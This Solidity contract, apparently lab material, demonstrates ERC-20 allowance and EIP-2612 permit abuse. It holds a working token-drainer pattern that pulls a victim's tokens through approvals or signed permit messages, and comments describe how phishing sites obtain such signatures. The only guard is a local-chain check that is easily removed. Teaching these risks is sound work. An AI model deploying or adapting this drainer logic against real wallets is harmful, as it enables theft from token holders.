// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/extensions/IERC20Permit.sol";

/*
 * ============================================================================
 * WARNING: EDUCATIONAL TOY ATTACKER CONTRACT — LOCAL TEACHING ONLY!
 * ============================================================================
 * - This contract is intentionally simple and exists ONLY to demonstrate
 *   ERC-20 allowance and EIP-2612 permit risks on a local Hardhat chain.
 * - It enforces `block.chainid == 31337` so it will refuse to run on any
 *   non-local network.
 * - NEVER deploy this to a public network or use it against real users.
 * ============================================================================
 */
contract ToyDrainer {
    event ToyPullExecuted(
        address indexed token,
        address indexed victim,
        uint256 amount,
        string method
    );

    constructor() {
        require(block.chainid == 31337, "TOY CONTRACT: LOCAL TEST CHAIN ONLY");
    }

    /**
     * @notice Pulls ERC-20 tokens from `victim` using an existing allowance.
     * @dev Works ONLY if `victim` previously called `token.approve(address(this), amount)`.
     *      // VULNERABLE: When a user grants a large or unlimited ERC-20 approval to an
     *      // untrusted contract, that contract can call transferFrom() at any time to
     *      // drain up to the approved allowance without asking the user again.
     */
    function pullFunds(address token, address victim, uint256 amount) external {
        require(block.chainid == 31337, "TOY CONTRACT: LOCAL TEST CHAIN ONLY");

        bool success = IERC20(token).transferFrom(victim, address(this), amount);
        require(success, "transferFrom failed");

        emit ToyPullExecuted(token, victim, amount, "transferFrom");
    }

    /**
     * @notice Submits an off-chain EIP-2612 permit signature and immediately pulls tokens.
     * @dev Demonstrates how a single signed off-chain Permit message grants spending
     *      permission without the victim ever sending an on-chain approve() transaction.
     *      // VULNERABLE: Phishing sites can trick beginners into signing a gasless
     *      // ERC-20 Permit message, letting an attacker submit permit() + transferFrom()
     *      // in one transaction to take the approved tokens.
     */
    function pullWithPermit(
        address token,
        address victim,
        uint256 value,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external {
        require(block.chainid == 31337, "TOY CONTRACT: LOCAL TEST CHAIN ONLY");

        // Step 1: Use the victim's signed Permit message to set allowance on-chain
        // (This may be an unlimited MaxUint256 allowance in Lab 2 Vulnerable Mode)
        IERC20Permit(token).permit(victim, address(this), value, deadline, v, r, s);

        // Step 2: Pull up to `value`, capped at the victim's actual token balance
        uint256 victimBalance = IERC20(token).balanceOf(victim);
        uint256 pullAmount = value < victimBalance ? value : victimBalance;
        require(pullAmount > 0, "Victim has 0 tokens to pull");

        bool success = IERC20(token).transferFrom(victim, address(this), pullAmount);
        require(success, "transferFrom failed");

        emit ToyPullExecuted(token, victim, pullAmount, "permit+transferFrom");
    }
}
